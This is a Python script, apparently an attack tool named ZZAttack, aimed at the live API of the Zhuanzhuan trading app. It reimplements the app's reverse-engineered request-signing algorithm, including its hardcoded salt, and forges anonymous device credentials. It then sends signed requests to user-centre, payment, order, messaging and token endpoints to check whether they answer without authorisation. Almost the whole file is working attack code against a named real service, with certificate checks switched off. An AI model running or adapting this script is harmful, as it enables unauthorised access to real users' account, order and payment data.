#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""批量验证高价值接口（匿名伪造凭据 + 完整签名链）。

测试矩阵:
- 免签已知: getsearchword
- 签名需验: search, getsearchrecordv2, zzusercenter/get, zzpaymentcenter/query,
            platform_order/get, im_logic/generate, token
"""
import hashlib, json, sys, time, uuid
from urllib.parse import quote_plus, urlencode
import requests, urllib3
urllib3.disable_warnings()

SKIP_PARAM = {"logId","reqUid","logStr","clientIp","version","appType","token",
              "UPLOADED_LOGFILE_KEY","UPLOADED_LOGFILE_NAME","lat","lon",
              "headerMap","cookieMap","realUrl"}

def is_legal(s):
    if s is None or len(s) > 1024 or s in SKIP_PARAM:
        return False
    return all((c.isalnum() or c == '_') for c in s) and len(s) > 0

def get_sort_params(params):
    sb = ""
    for k in sorted(params.keys()):
        if k:
            sb += k + "=" + ("" if params.get(k) is None else str(params[k]))
    return quote_plus(sb, safe="-_.*")

def make_stream(payload, device_id):
    n, m = len(payload), len(device_id)
    return bytes(payload[(2*i) % n] ^ device_id[(2*i+1) % m] for i in range(n))

def native_get_sign(payload, device_id):
    data = payload.encode("utf-8"); did = device_id.encode("utf-8")
    stream = make_stream(data, did)
    return "%032x" % int.from_bytes(hashlib.md5(stream + b"smiletozz").digest(), "big")

def build_sign(headers, body_params, query_params, device_id, zztk=""):
    reqT = str(int(time.time() * 1000))
    m = {}
    for name in headers:
        if name.lower() == "cookie":
            continue
        if is_legal(name) and headers.get(name) is not None:
            m[name] = headers[name]
    m["zztk"] = zztk
    m["zzReqT"] = reqT
    for k, v in body_params.items():
        if is_legal(k) and v is not None and v != "null" and v != "undefined":
            m[k] = v
    for k, v in query_params.items():
        if is_legal(k) and v is not None and v != "null" and v != "undefined":
            m[k] = v
    all_param = "|".join(m.keys())
    sp = get_sort_params(m)
    sign = native_get_sign(sp, device_id) if sp else ""
    return all_param, sign, reqT, sp

class ZZAttack:
    def __init__(self, device_id=None):
        self.device_id = device_id or uuid.uuid4().hex.upper()[:32]
        self.s = requests.Session()
    def anon_id58(self):
        r = self.s.get("https://app.zhuanzhuan.com/api/getsearchword",
                       headers={"User-Agent": "Dalvik/2.1.0 (Linux; U; Android 12; HONOR)"},
                       timeout=15, verify=False)
        return self.s.cookies.get("id58", "")
    def call(self, path, body=None, query=None, method="POST", name="", extra_cookies=""):
        url = "https://app.zhuanzhuan.com" + path
        headers = {
            "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 12; HONOR SDY-AN00 Build/SKQ1.220521.001)",
            "Accept": "application/json",
            "Accept-Encoding": "gzip",
            "Connection": "keep-alive",
            "Host": "app.zhuanzhuan.com",
            "Content-Type": "application/x-www-form-urlencoded; charset=utf-8",
        }
        body = body or {}
        query = query or {}
        all_param, sign, reqT, sp = build_sign(headers, body, query, self.device_id)
        final_url = url + ("?" if query else "") + urlencode(query)
        final_headers = dict(headers)
        ck = f"id58={self.id58}; tk={self.device_id}"
        if extra_cookies:
            ck += "; " + extra_cookies
        final_headers["Cookie"] = ck
        final_headers["zzReqAllParam"] = all_param
        final_headers["zzReqSign"] = sign
        final_headers["zzReqT"] = reqT
        final_headers["zzht"] = "a_15"
        try:
            if method == "POST":
                r = requests.post(final_url, data=body, headers=final_headers, timeout=20, verify=False)
            else:
                r = requests.get(final_url, headers=final_headers, timeout=20, verify=False)
            try:
                j = r.json()
                rc = j.get("respCode", j.get("code", j.get("errno", "?")))
                preview = json.dumps(j, ensure_ascii=False)[:400]
                verdict = f"PASS(rc={rc})" if str(rc) in ("0","200","0000","success") else f"CODE={rc}"
            except Exception:
                verdict = f"HTTP{r.status_code}"
                preview = r.text[:200]
            print(f"[{verdict}] {name}\n    {path}\n    body={json.dumps(body,ensure_ascii=False)[:120]}\n    resp: {preview}\n")
        except Exception as e:
            print(f"[ERR] {name} {path}: {e}\n")

if __name__ == "__main__":
    z = ZZAttack()
    z.id58 = z.anon_id58()
    print("anon id58:", z.id58, "devId:", z.device_id)
    print("=" * 70)
    now = str(int(time.time()*1000))
    # 1 基线
    z.call("/zz/transfer/search", {"keyword":"iphone 13","pagesize":"20","usePgParam":"1",
           "requestmark":now,"sessionStr":'{"pageName":"search","page":1}',"search_9_0_0":"B",
           "searchAccurateFilterAB":"2","recModelAB":"1","changeIntention":"0","b2cInfoCardAB":"A",
           "searchStandardPropertiesAB":"1","searchWord":"iphone 13"}, name="baseline search")
    # 2 搜索记录 (用户行为)
    z.call("/zz/transfer/getsearchrecordv2", {"pagesize":"20","requestmark":now,"sessionStr":'{"pageName":"search","page":1}'}, name="search history v2")
    # 3 用户中心
    z.call("/zz/v2/zzusercenter/get", {"requestmark":now,"sessionStr":'{"pageName":"mine","page":1}'}, name="user center get")
    # 4 支付中心查询
    z.call("/zzopen/zzpaymentcenter/query", {"requestmark":now,"sessionStr":'{"pageName":"pay","page":1}'}, name="payment center query")
    # 5 平台订单
    z.call("/api/platform_order/get", {"requestmark":now,"sessionStr":'{"pageName":"order","page":1}'}, name="platform order get")
    # 6 IM 会话生成
    z.call("/zzopen/im_logic/generate", {"requestmark":now,"sessionStr":'{"pageName":"im","page":1}'}, name="im_logic generate")
    # 7 token
    z.call("/zzopen/token", {"requestmark":now,"sessionStr":'{"pageName":"token","page":1}'}, name="zzopen token")